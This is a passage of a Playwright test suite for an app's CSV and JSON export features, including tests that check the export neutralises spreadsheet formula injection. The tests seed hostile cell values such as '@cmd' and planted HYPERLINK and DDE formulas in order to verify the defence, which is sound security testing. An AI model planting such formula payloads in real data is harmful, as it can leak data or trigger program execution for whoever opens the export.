        page.getByRole('button', { name: 'Enregistrer', exact: true }),
        'the control button rendered untranslated — the catalog, not the grid, is the problem'
      ).toBeVisible()

      // The selection export is the grid's own control; a ticked row arms it
      const gridRegion = page.locator('#contrats-table')
      await expect(gridRegion).toBeVisible()
      await gridRegion
        .getByRole('row', { name: /CT-001/ })
        .getByRole('checkbox')
        .check()

      // THEN: the selection-export control speaks the operator's language, in
      // BOTH channels. Asserting only the visible text would accept a build that
      // translated the glass and left `aria-label="Export selected"` underneath
      // it — which is worse than no translation: the accessible name OVERRIDES
      // the visible one, so a screen reader would announce English words that
      // appear nowhere on the operator's screen.
      const exportSelected = gridRegion.getByRole('button', {
        name: 'Exporter la sélection',
        exact: true,
      })
      await expect(
        exportSelected,
        'no grid button carries the translated accessible name'
      ).toHaveCount(1)
      await expect(exportSelected).toHaveText('Exporter la sélection')

      // AND: the English literal is gone rather than shipped beside it. A
      // translation added as a second button, or left on the aria-label while
      // the text moved, would satisfy the assertion above and still show the
      // operator a control they did not ask for.
      await expect(
        gridRegion.getByRole('button', { name: 'Export selected', exact: true }),
        'the untranslated label is still on the grid'
      ).toHaveCount(0)
    }
  )

  // ============================================================================
  // Sub-feature: Export to JSON (APP-CSV-JSON-EXPORT-001..002)
  // ============================================================================

  test(
    'APP-CSV-JSON-EXPORT-001: should download JSON file with array of record objects',
    { tag: ['@spec', '@domain:pages'] },
    async ({ page, startServerWithSchema, createAuthenticatedUser, executeQuery }) => {
      // GIVEN: A table with records
      await startServerWithSchema({
        name: 'test-app',
        auth: { strategies: [{ type: 'emailAndPassword' }] },
        tables: [
          {
            name: 'products',
            fields: [
              { name: 'name', type: 'single-line-text' },
              { name: 'sku', type: 'single-line-text' },
              { name: 'price', type: 'number' },
              { name: 'category', type: 'single-line-text' },
            ],
          },
        ],
        pages: [
          {
            name: 'products-list',
            path: '/products',
            meta: { lang: 'en-US', title: 'Products', description: 'Products catalog' },
            components: [
              {
                type: 'button',
                content: 'Export JSON',
                action: {
                  type: 'fetch',
                  mode: 'download',
                  url: '/api/tables/products/export?format=json',
                  filename: 'products.json',
                },
              },
              {
                type: 'table',
                props: { id: 'products-table' },
                dataSource: { table: 'products', mode: 'list' },
              },
            ],
          },
        ],
      })

      await createAuthenticatedUser({ email: 'user@test.example', password: 'Pass1234!' })

      await executeQuery([
        "INSERT INTO products (name, sku, price, category) VALUES ('Wireless Mouse', 'WM-001', 29, 'Peripherals')",
        "INSERT INTO products (name, sku, price, category) VALUES ('Mechanical Keyboard', 'KB-002', 89, 'Peripherals')",
        "INSERT INTO products (name, sku, price, category) VALUES ('USB-C Hub', 'HB-003', 45, 'Accessories')",
      ])

      // WHEN: The user presses the Export JSON button composed above the grid
      await page.goto('/products')
      const [download] = await Promise.all([
        page.waitForEvent('download'),
        page.getByRole('button', { name: 'Export JSON' }).click(),
      ])

      // THEN: A JSON file downloads with an array of record objects
      expect(download.suggestedFilename()).toMatch(/products.*\.json$/i)

      const content = await download.path().then((p) => readFile(p!, 'utf-8'))
      const data = JSON.parse(content)

      expect(Array.isArray(data)).toBe(true)
      expect(data).toHaveLength(3)
      expect(data[0]).toHaveProperty('name')
      expect(data[0]).toHaveProperty('sku')
      expect(data[0]).toHaveProperty('price')
      expect(data.find((r: { name: string }) => r.name === 'Wireless Mouse')).toBeDefined()
    }
  )

  test(
    'APP-CSV-JSON-EXPORT-002: should use table field IDs (not display labels) in JSON export for API compatibility',
    { tag: ['@spec', '@domain:pages'] },
    async ({ request, startServerWithSchema, createAuthenticatedUser, executeQuery }) => {
      // GIVEN: A table with field names that could differ from display labels
      await startServerWithSchema({
        name: 'test-app',
        auth: { strategies: [{ type: 'emailAndPassword' }] },
        tables: [
          {
            name: 'contacts',
            fields: [
              { name: 'full_name', type: 'single-line-text' },
              { name: 'email_address', type: 'single-line-text' },
              { name: 'phone_number', type: 'single-line-text' },
            ],
          },
        ],
      })

      await createAuthenticatedUser({ email: 'user@test.example', password: 'Pass1234!' })

      await executeQuery([
        "INSERT INTO contacts (full_name, email_address, phone_number) VALUES ('Alice Martin', 'alice@acme.example', '555-0101')",
      ])

      // WHEN: The JSON export API is called
      const response = await request.get('/api/tables/contacts/export?format=json')

      // THEN: Field names use the table's field IDs for API compatibility
      expect(response.status()).toBe(200)
      expect(response.headers()['content-type']).toContain('application/json')

      const data = await response.json()
      expect(Array.isArray(data)).toBe(true)
      expect(data[0]).toHaveProperty('full_name', 'Alice Martin')
      expect(data[0]).toHaveProperty('email_address', 'alice@acme.example')
      expect(data[0]).toHaveProperty('phone_number', '555-0101')
      // Should NOT have display-label-style keys
      expect(data[0]).not.toHaveProperty('Full Name')
      expect(data[0]).not.toHaveProperty('Email Address')
    }
  )

  // ============================================================================
  // Sub-feature: `fields=` and link columns (APP-CSV-JSON-EXPORT-003,
  // APP-CSV-EXPORT-006, -007)
  //
  // `fields=` names what an export holds and in which order, in JSON as in CSV. A link to several
  // records prints their names in the CSV, where a person reads them, and keeps their ids in the
  // JSON, for a program to follow.
  // ============================================================================

  test(
    'APP-CSV-JSON-EXPORT-003: a JSON export naming fields returns only those fields, in the order named',
    { tag: ['@spec', '@domain:pages'] },
    async ({ request, startServerWithSchema, createAuthenticatedAdmin }) => {
      // GIVEN: a quote with a reference, an amount and two suppliers
      await startServerWithSchema(joineryQuotesApp)
      await createAuthenticatedAdmin({ email: 'marion@atelier-leclerc.example' })
      await seedQuoteWithSuppliers(request)

      // WHEN: the admin exports the quotes as JSON naming the amount, then the
      // reference
      const response = await request.get(
        '/api/tables/quotes/export?format=json&fields=amount,reference'
      )

      // THEN: each object holds those two keys, in that order, and no other
      // field — the suppliers are left out
      expect(response.status()).toBe(200)
      const rows = (await response.json()) as readonly Readonly<Record<string, unknown>>[]
      expect(rows).toHaveLength(1)
      expect(Object.keys(rows[0] ?? {}).filter((key) => key !== 'id')).toEqual([
        'amount',
        'reference',
      ])
      expect(rows[0]?.['reference']).toBe('DV-2026-0142')

      // CONTROL: naming no field still exports every field, suppliers included
      const all = (await (
        await request.get('/api/tables/quotes/export?format=json')
      ).json()) as readonly Readonly<Record<string, unknown>>[]
      expect(Object.keys(all[0] ?? {})).toEqual(
        expect.arrayContaining(['reference', 'amount', 'suppliers'])
      )
    }
  )

  test(
    'APP-CSV-EXPORT-006: a CSV export naming fields writes its columns in the order named',
    { tag: ['@spec', '@domain:pages'] },
    async ({ request, startServerWithSchema, createAuthenticatedAdmin }) => {
      // GIVEN: a quote whose table declares the reference before the amount
      await startServerWithSchema(joineryQuotesApp)
      await createAuthenticatedAdmin({ email: 'marion@atelier-leclerc.example' })
      await seedQuoteWithSuppliers(request)

      // WHEN: the admin exports the quotes as CSV naming the amount first
      const response = await request.get('/api/tables/quotes/export?fields=amount,reference')

      // THEN: the header and the row follow the order named, not the table's
      expect(response.status()).toBe(200)
      const [header, row] = (await response.text()).trimEnd().split('\n')
      expect(header).toBe('amount,reference')
      expect(row).toBe('1250.5,DV-2026-0142')
    }
  )

  test(
    'APP-CSV-EXPORT-007: a CSV export prints a link to several records as their names, while the JSON export keeps their ids',
    { tag: ['@spec', '@domain:pages'] },
    async ({ request, startServerWithSchema, createAuthenticatedAdmin }) => {
      // GIVEN: a quote linked to two suppliers
      await startServerWithSchema(joineryQuotesApp)
      await createAuthenticatedAdmin({ email: 'marion@atelier-leclerc.example' })
      const { supplierIds } = await seedQuoteWithSuppliers(request)

      // WHEN: the admin exports the reference and the suppliers, as CSV then JSON
      const csv = await request.get('/api/tables/quotes/export?fields=reference,suppliers')
      const json = await request.get(
        '/api/tables/quotes/export?format=json&fields=reference,suppliers'
      )

      // THEN: the CSV suppliers cell names both suppliers, as the grid does,
      // and prints no id
      expect(csv.status()).toBe(200)
      const [header = '', row = ''] = (await csv.text()).trimEnd().split('\n')
      expect(header).toBe('reference,suppliers')
      const suppliersCell = row.slice('DV-2026-0142,'.length)
      expect(suppliersCell).toContain('Scierie du Hainaut')
      expect(suppliersCell).toContain('Quincaillerie Morel')
      expect(suppliersCell).not.toMatch(/^"?\d+(, ?\d+)*"?$/)

      // AND: the JSON export keeps the suppliers' ids, for a program to follow
      expect(json.status()).toBe(200)
      const rows = (await json.json()) as readonly { readonly suppliers?: readonly unknown[] }[]
      expect((rows[0]?.suppliers ?? []).map(String).toSorted()).toEqual(
        supplierIds.map(String).toSorted()
      )
    }
  )

  // A viewer may read no field of the visits, so the grid asks the export for
  // `id,createdAt,updatedAt`, and the file holds those system columns under their header.
  test(
    'APP-CSV-EXPORT-SELECTED-008: a reader who may read no field of the table exports the rows they ticked with a header of the system columns, one line per ticked row',
    { tag: ['@spec', '@domain:pages'] },
    async ({ page, startServerWithSchema, executeQuery, createAuthenticatedViewer }) => {
      // GIVEN: three site visits on a table none of whose fields a viewer may
      // read by default, shown in a selectable grid
      await startServerWithSchema(siteVisitsGridApp)
      await executeQuery(
        `INSERT INTO site_visits (visit_day, address, crew_size) VALUES
          ('2026-10-21', '14 rue des Tanneurs Rêveurs, Sablé', 3),
          ('2026-10-23', '2 place du Marché aux Nuages, Sablé', 2),
          ('2026-10-27', '9 chemin des Saules Bavards, Parcé', 4)`
      )
      const stored = await executeQuery(`SELECT id FROM site_visits ORDER BY id`)
      const ids = stored.rows.map((row) => String(row.id))
      expect(ids).toHaveLength(3)

      // WHEN: a viewer ticks the first two rows and presses Export selected
      await createAuthenticatedViewer({ email: 'apprenti@atelier-leclerc.example' })
      await page.goto('/site-visits')
      await expect(page.locator('tbody tr[data-row-id]')).toHaveCount(3)
      await page.getByRole('checkbox', { name: 'Select row 1', exact: true }).click()
      await page.getByRole('checkbox', { name: 'Select row 2', exact: true }).click()
      const [download] = await Promise.all([
        page.waitForEvent('download'),
        page.getByRole('button', { name: 'Export selected' }).click(),
      ])

      // THEN: the file opens with a header of the system columns and holds
      // exactly two lines, each naming one ticked visit — no blank line
      const content = await download.path().then((p) => readFile(p!, 'utf-8'))
      const [header = '', ...lines] = content.trimEnd().split('\n')
      expect(header).toBe('id,createdAt,updatedAt')
      expect(lines).toHaveLength(2)
      expect(lines.every((line) => line.trim() !== '')).toBe(true)
      const exported = lines.map((line) => line.split(',')[0] ?? '')
      expect(exported.every((id) => ids.includes(id))).toBe(true)
      expect(new Set(exported).size).toBe(2)

      // AND: no hidden value reaches the file
      expect(content).not.toContain('Tanneurs')
    }
  )

  // ============================================================================
  // Sub-feature: Formula neutralisation on every CSV export (APP-CSV-EXPORT-FORMULA-001..005)
  //
  // A CSV export is opened in Excel, LibreOffice or Google Sheets, and those
  // programs evaluate a cell that starts with `=`, `+`, `-` or `@` as a
  // formula — and treat a leading tab or carriage return the same way once it
  // is trimmed. A visitor who can write a string anywhere the operator later
  // exports (a public form, a sign-up name, a record) can therefore plant
  // `=HYPERLINK(...)` (one click leaks the neighbouring cells to their server)
  // or a DDE call (`=cmd|...`, which prompts to run a program).
  //
  // The rule every road must follow (OWASP "CSV Injection"): a STRING cell
  // whose first character is one of those six is written with a leading `'`,
  // BEFORE the usual RFC 4180 quoting. A cell the export holds as a NUMBER is
  // written as-is — a negative balance stays `-5` and still sums in the
  // spreadsheet. Each test below pairs the neutralised cells with that numeric
  // control, so an implementation that prefixes everything fails as surely as
  // one that prefixes nothing.
  //
  // One test per export road: the records export route, the selected-rows path of that route, the
  // client-side serialiser a system-source grid uses, the operator console's users directory, and
  // the form submissions export.
  // ============================================================================

  test(
    'APP-CSV-EXPORT-FORMULA-001: a records CSV export neutralises every leading formula character and leaves numbers alone',
    { tag: ['@spec', '@domain:pages'] },
    async ({ request, startServerWithSchema, createAuthenticatedUser }) => {
      // GIVEN: an accounts table whose company names were typed by people the
      // operator does not control, one per dangerous leading character, plus an
      // ordinary name and a negative balance as controls.
      await startServerWithSchema({
        name: 'test-app',
        auth: { strategies: [{ type: 'emailAndPassword' }] },
        tables: [
          {
            name: 'accounts',
            fields: [
              { name: 'reference', type: 'single-line-text' },
              { name: 'company', type: 'single-line-text' },
              { name: 'balance', type: 'number' },
            ],
          },
        ],
      })
      await createAuthenticatedUser({ email: 'user@test.example', password: 'Pass1234!' })

      const companies: readonly (readonly [string, string])[] = [
        ['ACC-001', FORMULA_HYPERLINK],
        ['ACC-002', FORMULA_DDE],
        ['ACC-003', '+1'],
        ['ACC-004', '-1'],
        ['ACC-005', '@cmd'],
        ['ACC-006', '\tPadded Ltd'],
        ['ACC-007', '\rReturn Ltd'],
        ['ACC-008', 'Acme Corp'],
      ]
      for (const [reference, company] of companies) {
        const created = await request.post('/api/tables/accounts/records', {
          data: { fields: { reference, company, balance: -5 } },
        })
        expect(created.status(), `seeding ${reference}`).toBe(201)
      }

      // WHEN: the operator exports the table as CSV
      const response = await request.get(
        '/api/tables/accounts/export?format=csv&fields=reference,company,balance'
      )

      // THEN: the export succeeded and carries every row (control: a refusal
      // or an empty file would satisfy nothing below by accident)
      expect(response.status()).toBe(200)
      expect(response.headers()['content-type']).toContain('text/csv')
      const lines = (await response.text()).split('\n').filter((line) => line !== '')
      expect(lines[0]).toBe('reference,company,balance')
      expect(lines).toHaveLength(companies.length + 1)

      // AND: each string cell that starts with a formula character is prefixed
      // with `'`, and the prefix sits INSIDE the RFC 4180 quotes when the cell
      // needs them (the HYPERLINK carries commas and quotes, the CR forces
      // quoting on its own).
      expect(lines).toContain(`ACC-001,${FORMULA_HYPERLINK_CELL},-5`)
      expect(lines).toContain(`ACC-002,${FORMULA_DDE_CELL},-5`)
      expect(lines).toContain(`ACC-003,'+1,-5`)
      expect(lines).toContain(`ACC-004,'-1,-5`)
      expect(lines).toContain(`ACC-005,'@cmd,-5`)
      expect(lines).toContain(`ACC-006,'\tPadded Ltd,-5`)
      expect(lines).toContain(`ACC-007,"'\rReturn Ltd",-5`)

      // AND (control): an ordinary string is untouched, and the numeric
      // balance `-5` — a number in the table, not text — is written bare on
      // every row rather than as `'-5`.
      expect(lines).toContain('ACC-008,Acme Corp,-5')
      expect(lines.join('\n')).not.toContain("'-5")
    }
  )

  test(
    'APP-CSV-EXPORT-FORMULA-002: an Export selected download neutralises a formula in the ticked rows',
    { tag: ['@spec', '@domain:pages'] },
    async ({ request, startServerWithSchema, createAuthenticatedUser }) => {
      // GIVEN: two accounts, one of them carrying a planted HYPERLINK
      await startServerWithSchema({
        name: 'test-app',
        auth: { strategies: [{ type: 'emailAndPassword' }] },
        tables: [
          {
            name: 'accounts',
            fields: [
              { name: 'reference', type: 'single-line-text' },
              { name: 'company', type: 'single-line-text' },
              { name: 'balance', type: 'number' },
            ],
          },
        ],
      })
      await createAuthenticatedUser({ email: 'user@test.example', password: 'Pass1234!' })

      const planted = await request.post('/api/tables/accounts/records', {
        data: { fields: { reference: 'ACC-101', company: FORMULA_HYPERLINK, balance: -5 } },
      })
      expect(planted.status()).toBe(201)
      const plantedId = String(((await planted.json()) as { readonly id: unknown }).id)
      const other = await request.post('/api/tables/accounts/records', {
        data: { fields: { reference: 'ACC-102', company: 'Globex Inc', balance: 2750 } },
      })
      expect(other.status()).toBe(201)

      // WHEN: only the planted row is exported, through the same wire shape the
      // grid's "Export selected" sends for a DB-table source
      const response = await request.get(
        `/api/tables/accounts/export?format=csv&recordIds=${plantedId}&fields=reference,company,balance`
      )

      // THEN: the selection was honoured (control) ...
      expect(response.status()).toBe(200)
      const lines = (await response.text()).split('\n').filter((line) => line !== '')
      expect(lines).toHaveLength(2)
      expect(lines.join('\n')).not.toContain('ACC-102')

      // AND: the planted cell is neutralised while the numeric balance is not
      expect(lines[1]).toBe(`ACC-101,${FORMULA_HYPERLINK_CELL},-5`)
    }
  )

  test(
    'APP-CSV-EXPORT-FORMULA-003: a system-source grid selection export neutralises a formula the endpoint returned',
    { tag: ['@spec', '@domain:pages'] },
    async ({ page, startServerWithSchema, signUp, signIn }) => {
      // GIVEN: an operator grid fed by the users directory endpoint — no DB
      // table, so "Export selected" serialises the held rows in the browser —
      // and a self-registered account whose display name is a HYPERLINK.
      await startServerWithSchema(
        {
          name: 'test-app',
          auth: { strategies: [{ type: 'emailAndPassword' }] },
          pages: [
            {
              id: 'people',
              name: 'people-list',
              path: '/people',
              meta: { lang: 'en-US', title: 'People', description: 'Registered accounts' },
              components: [
                {
                  type: 'table',
                  props: { id: 'people-table' },
                  dataSource: {
                    system: { endpoint: '/api/admin/users', rowsKey: 'users', idKey: 'id' },
                  },
                  columns: [
                    { field: 'name', label: 'Name' },
                    { field: 'email', label: 'Email' },
                  ],
                  selection: { mode: 'multiple', showCheckboxes: true },
                  emptyMessage: 'No accounts',
                },
              ],
            },
          ],
        },
        { adminBootstrap: ADMIN_FOR_SYSTEM_SOURCE }
      )
      await signUp({
        email: 'mallory@example.com',
        password: 'MalloryPass123!',
        name: FORMULA_HYPERLINK,
      })
      await signIn({
        email: ADMIN_FOR_SYSTEM_SOURCE.email,
        password: ADMIN_FOR_SYSTEM_SOURCE.password,
      })

      // WHEN: the operator ticks the planted account and exports the selection
      await page.goto('/people')
      await waitForIslandReady(page, '[data-island="table"]')
      const plantedRow = page.getByRole('row').filter({ hasText: 'mallory@example.com' })
      await expect(plantedRow).toHaveCount(1)
      const checkbox = plantedRow.getByRole('checkbox')
      await checkbox.click()
      await expect(checkbox).toBeChecked()
      const [download] = await Promise.all([
        page.waitForEvent('download'),
        page.getByRole('button', { name: 'Export selected', exact: true }).click(),
      ])

      // THEN: the file holds the ticked row (control), with the name prefixed
      const content = await download.path().then((p) => readFile(p!, 'utf-8'))
      const lines = content.split('\n').filter((line) => line !== '')
      expect(lines[0]).toBe('name,email')
      expect(lines).toHaveLength(2)
      expect(lines[1]).toBe(`${FORMULA_HYPERLINK_CELL},mallory@example.com`)
    }
  )

  test(
    'APP-CSV-EXPORT-FORMULA-004: the operator users directory CSV neutralises a formula typed as a sign-up name',
    { tag: ['@spec', '@domain:pages'] },
    async ({ request, startServerWithSchema, signUp, createAuthenticatedAdmin }) => {
      // GIVEN: an app open to self-registration, and a visitor who registered
      // with a HYPERLINK as their name
      await startServerWithSchema({
        name: 'test-app',
        auth: { strategies: [{ type: 'emailAndPassword' }] },
      })
      await signUp({
        email: 'mallory@example.com',
        password: 'MalloryPass123!',
        name: FORMULA_HYPERLINK,
      })

      // WHEN: an administrator downloads the users directory as CSV
      await createAuthenticatedAdmin({ email: 'admin@example.com', password: 'AdminPass123!' })
      const response = await request.get('/api/admin/users?format=csv')

      // THEN: the download carries the planted account (control) ...
      expect(response.status()).toBe(200)
      expect(response.headers()['content-type']).toContain('text/csv')
      const lines = (await response.text()).split(/\r?\n/).filter((line) => line !== '')
      const planted = lines.find((line) => line.includes('mallory@example.com'))
      expect(planted, 'the planted account is missing from the export').toBeDefined()

      // AND: its name cell is neutralised, not written as a live formula
      expect(planted).toContain(`,mallory@example.com,${FORMULA_HYPERLINK_CELL},`)
    }
  )

  test(
    'APP-CSV-EXPORT-FORMULA-005: a form submissions CSV export neutralises formulas an anonymous visitor submitted',
    { tag: ['@spec', '@domain:pages'] },
    async ({ request, startServerWithSchema, createAuthenticatedAdmin }) => {
      // GIVEN: a public contact form (no `access` block, so anyone may submit)
      await startServerWithSchema({
        name: 'test-app',
        auth: { strategies: [{ type: 'emailAndPassword' }] },
        tables: [
          {
            name: 'leads',
            fields: [
              { name: 'company', type: 'single-line-text' },
              { name: 'message', type: 'long-text' },
              { name: 'headcount', type: 'number' },
            ],
          },
        ],
        forms: [
          {
            id: 1,
            name: 'contact',
            title: 'Contact us',
            submitTo: { table: 'leads' },
            fields: [
              { kind: 'table-field', column: 'company' },
              { kind: 'table-field', column: 'message' },
              { kind: 'table-field', column: 'headcount' },
            ],
          },
        ],
      })

      // AND: an anonymous visitor submitted a HYPERLINK and a DDE call, beside a
      // numeric answer (no session — this is the front door)
      const submission = await request.post('/api/forms/contact/submissions', {
        data: { company: FORMULA_HYPERLINK, message: FORMULA_DDE, headcount: -5 },
      })
      expect(submission.status()).toBe(201)

      // WHEN: an administrator exports the form's submissions
      await createAuthenticatedAdmin({ email: 'admin@example.com', password: 'AdminPass123!' })
      const response = await request.get('/api/admin/forms/contact/submissions/export?format=csv')

      // THEN: the export carries the one submission (control) ...
      expect(response.status()).toBe(200)
      const lines = (await response.text()).split(/\r?\n/).filter((line) => line !== '')
      // The ledger's columns come first, `classification` among them (empty for a
      // form that declares no label), then one column per question.
      expect(lines[0]).toBe('id,submitted_at,status,classification,company,message,headcount')
      expect(lines).toHaveLength(2)

      // AND: both submitted strings are neutralised and the number is not
      const expectedTail = `,${FORMULA_HYPERLINK_CELL},${FORMULA_DDE_CELL},-5`
      expect(lines[1]?.slice(-expectedTail.length)).toBe(expectedTail)
    }
  )

  // ============================================================================
  // REGRESSION TEST (@regression) — multi-server, per-step resetPublicSchema
  // Covers every sub-feature end-to-end:
  //   - Full table CSV (APP-CSV-EXPORT-001..005)
  //   - Selected rows (APP-CSV-EXPORT-SELECTED-001..005)
  //   - JSON (APP-CSV-JSON-EXPORT-001..002)
  //   - Formula neutralisation on every CSV road (APP-CSV-EXPORT-FORMULA-001..005)
  //   - Selection bar in the grid bottom bar (APP-CSV-EXPORT-SELECTED-007)
  //   - `fields=` order and link names (APP-CSV-JSON-EXPORT-003,
  //     APP-CSV-EXPORT-006, -007)
  //   - Export selected for a reader of no field (APP-CSV-EXPORT-SELECTED-008)
  // ============================================================================

  test(
    'APP-CSV-EXPORT-WORKFLOW-REGRESSION: user can complete full CSV/JSON export workflow end-to-end',
    { tag: ['@regression', '@domain:pages'] },
    async ({
      page,
      request,
      startServerWithSchema,
      createAuthenticatedUser,
      createAuthenticatedAdmin,
      createAuthenticatedViewer,
      signUp,
      signIn,
      executeQuery,
    }) => {
      test.setTimeout(240_000)

      // The regression cycles through multiple server processes to exercise
      // independent sub-features (full CSV / selected rows / JSON). Reset the
      // public schema between restarts to avoid session/auth/data leaking
      // between scenarios.
      const resetPublicSchema = async () => {
        await executeQuery([
          `DROP SCHEMA IF EXISTS public CASCADE`,
          `CREATE SCHEMA public`,
          `GRANT ALL ON SCHEMA public TO public`,
          `TRUNCATE system.schema_checksum`,
          `DO $$ BEGIN IF EXISTS (SELECT 1 FROM information_schema.tables WHERE table_schema = 'auth' AND table_name = 'user') THEN EXECUTE 'TRUNCATE TABLE auth."user" CASCADE'; END IF; END $$;`,
        ])
      }

      // ── Server A: Full table CSV export (APP-CSV-EXPORT-001..005) ──

      await test.step('APP-CSV-EXPORT-001: Download CSV with all visible rows', async () => {
        await resetPublicSchema()
        await startServerWithSchema({
          name: 'export-regression-csv',
          auth: { strategies: [{ type: 'emailAndPassword' }] },
          tables: [
            {
              name: 'contacts',
              fields: [
                { name: 'name', type: 'single-line-text' },
                { name: 'email', type: 'single-line-text' },
                { name: 'company', type: 'single-line-text' },
                { name: 'status', type: 'single-line-text' },
              ],
            },
          ],
          pages: [
            {
              name: 'contacts-list',
              path: '/contacts',
              meta: { lang: 'en-US', title: 'Contacts', description: 'Contacts list' },
              components: [
                {
                  type: 'button',
                  content: 'Export CSV',
                  action: {
                    type: 'fetch',
                    mode: 'download',
                    url: '/api/tables/contacts/export?format=csv',
                    filename: 'contacts.csv',
                  },
                },
                {
                  type: 'filter-bar',
                  publishes: { bindTo: 'contacts' },
                  fieldsFrom: { table: 'contacts' },
                },
                {
                  type: 'table',
                  props: { id: 'contacts-table' },
                  dataSource: {
                    table: 'contacts',
                    mode: 'list',
                    bindTo: 'contacts',
                    sharedFilter: {},
                  },
                  selection: { mode: 'multiple', showCheckboxes: true },
                },
              ],
            },
            {
              name: 'contacts-directory',
              path: '/contacts-directory',
              meta: { lang: 'en-US', title: 'Directory', description: 'Contacts without company' },
              components: [
                {
                  type: 'table',
                  props: { id: 'directory-table' },
                  dataSource: { table: 'contacts', mode: 'list' },
                  selection: { mode: 'multiple', showCheckboxes: true },
                  columns: [{ field: 'name' }, { field: 'email' }, { field: 'status' }],
                },
              ],
            },
          ],
        })
        await createAuthenticatedUser({ email: 'user@test.example', password: 'Pass1234!' })

        await executeQuery([
          "INSERT INTO contacts (name, email, company, status) VALUES ('Alice Martin', 'alice@acme.example', 'Acme Corp', 'active')",
          "INSERT INTO contacts (name, email, company, status) VALUES ('Bob Wilson', 'bob@globex.example', 'Globex Inc', 'active')",
          "INSERT INTO contacts (name, email, company, status) VALUES ('Clara Lee', 'clara@initech.example', 'Initech', 'inactive')",
        ])

        await page.goto('/contacts')
        const [download] = await Promise.all([
          page.waitForEvent('download'),
          page.getByRole('button', { name: 'Export CSV' }).click(),
        ])
        const content = await download.path().then((p) => readFile(p!, 'utf-8'))
        expect(content).toContain('Alice Martin')
        expect(content).toContain('Bob Wilson')
        expect(content).toContain('Clara Lee')
      })

      await test.step('APP-CSV-EXPORT-002: Export only filtered records', async () => {
        await page.goto('/contacts')
        await filterInBar(page, 'status', 'eq', 'active')
        await expect(page.getByRole('row', { name: /Clara Lee/i })).toHaveCount(0)
        for (const name of [/Alice Martin/i, /Bob Wilson/i]) {
          await page.getByRole('row', { name }).getByRole('checkbox').check()
        }
        const [download] = await Promise.all([
          page.waitForEvent('download'),
          page.getByRole('button', { name: 'Export selected', exact: true }).click(),
        ])
        const content = await download.path().then((p) => readFile(p!, 'utf-8'))
        expect(content).toContain('Alice Martin')
        expect(content).not.toContain('Clara Lee')
      })

      await test.step('APP-CSV-EXPORT-003: Export only the declared columns', async () => {
        await page.goto('/contacts-directory')
        await waitForIslandReady(page, '[data-island="table"]')
        await expect(page.locator('#directory-table')).toContainText('Alice Martin')
        await page
          .getByRole('row', { name: /Alice Martin/i })
          .getByRole('checkbox')
          .check()

        const [download] = await Promise.all([
          page.waitForEvent('download'),
          page.getByRole('button', { name: 'Export selected', exact: true }).click(),
        ])
        const content = await download.path().then((p) => readFile(p!, 'utf-8'))
        expect(content).not.toContain('company')
      })

      await test.step('APP-CSV-EXPORT-004: Format values as displayed', async () => {
        const response = await request.get('/api/tables/contacts/export?format=csv')
        expect(response.status()).toBe(200)
        const body = await response.text()
        expect(body).toContain('Alice Martin')
      })

      await test.step('APP-CSV-EXPORT-005: Stream large exports via API', async () => {
        const response = await request.get('/api/tables/contacts/export?format=csv')
        expect(response.status()).toBe(200)
        expect(response.headers()['content-type']).toContain('text/csv')
      })

      // ── Server B: Selected rows export (APP-CSV-EXPORT-SELECTED-001..003 + -005) ──

      await test.step('APP-CSV-EXPORT-SELECTED-001: Export only selected rows', async () => {
        await resetPublicSchema()
        await startServerWithSchema({
          name: 'export-regression-selected',
          auth: { strategies: [{ type: 'emailAndPassword' }] },
          tables: [
            {
              name: 'projects',
              fields: [
                { name: 'name', type: 'single-line-text' },
                { name: 'client', type: 'single-line-text' },
                { name: 'budget', type: 'number' },
              ],
            },
          ],
          pages: [
            {
              name: 'projects-list',
              path: '/projects',
              meta: { lang: 'en-US', title: 'Projects', description: 'Projects list' },
              components: [
                {
                  type: 'table',
                  props: { id: 'projects-table' },
                  dataSource: { table: 'projects', mode: 'list' },
                  selection: { mode: 'multiple', showCheckboxes: true },
                },
              ],
            },
          ],
        })
        await createAuthenticatedUser({ email: 'user@test.example', password: 'Pass1234!' })

        await executeQuery([
          "INSERT INTO projects (name, client, budget) VALUES ('Website Redesign', 'Acme Corp', 25000)",
          "INSERT INTO projects (name, client, budget) VALUES ('Mobile App', 'Globex Inc', 50000)",
          "INSERT INTO projects (name, client, budget) VALUES ('API Integration', 'Initech', 15000)",
        ])

        await page.goto('/projects')
        await waitForIslandReady(page, '[data-island="table"]')
        await expect(page.getByRole('row', { name: /Website Redesign/i })).toBeVisible()
        await page
          .getByRole('row', { name: /Website Redesign/i })
          .getByRole('checkbox')
          .check()

        const [download] = await Promise.all([
          page.waitForEvent('download'),
          page.getByRole('button', { name: 'Export selected', exact: true }).click(),
        ])
        const content = await download.path().then((p) => readFile(p!, 'utf-8'))
        expect(content).toContain('Website Redesign')
        expect(content).not.toContain('Mobile App')
      })

      await test.step('APP-CSV-EXPORT-SELECTED-002: No Export selected until a row is selected', async () => {
        await page.goto('/projects')
        await waitForIslandReady(page, '[data-island="table"]')
        const exportSelectedButton = page.getByRole('button', {
          name: 'Export selected',
          exact: true,
        })
        await expect(page.getByRole('row', { name: /Website Redesign/i })).toBeVisible()
        await expect(exportSelectedButton).toHaveCount(0)
      })

      await test.step('APP-CSV-EXPORT-SELECTED-003: Export via API with record IDs', async () => {
        const response = await request.get(
          '/api/tables/projects/export?format=csv&recordIds=1,2&fields=name,client'
        )
        expect(response.status()).toBe(200)
        const body = await response.text()
        expect(body).toContain('Website Redesign')
        expect(body).toContain('Mobile App')
      })

      await test.step('APP-CSV-EXPORT-SELECTED-005: A table-bound selection keeps the records export route', async () => {
        // The control of APP-CSV-EXPORT-SELECTED-004: serialising the held rows on EVERY grid would
        // leave the step above with no server to answer it.
        const exportRequests: string[] = []
        page.on('request', (r) => {
          if (r.url().includes('/export')) exportRequests.push(r.url())
        })

        await page.goto('/projects')
        await waitForIslandReady(page, '[data-island="table"]')
        await expect(page.getByRole('cell', { name: 'Website Redesign' })).toBeVisible()

        const rowCheckbox = page.getByRole('checkbox', { name: 'Select row 1', exact: true })
        await rowCheckbox.click()
        await expect(rowCheckbox).toBeChecked()

        const [download] = await Promise.all([
          page.waitForEvent('download'),
          page.getByRole('button', { name: 'Export selected', exact: true }).click(),
        ])

        const exportUrl = exportRequests.find((u) => u.includes('/api/tables/projects/export'))
        expect(exportUrl).toBeDefined()
        expect(exportUrl).toContain('recordIds=')

        // The server answered — without this the URL reading above would hold
        // just as well for a request that 404ed.
        const content = await download.path().then((p) => readFile(p!, 'utf-8'))
        expect(content).toContain('Website Redesign')
      })

      // ── Server C: JSON export (APP-CSV-JSON-EXPORT-001..002) ──

      await test.step('APP-CSV-JSON-EXPORT-001: Download JSON array of record objects', async () => {
        await resetPublicSchema()
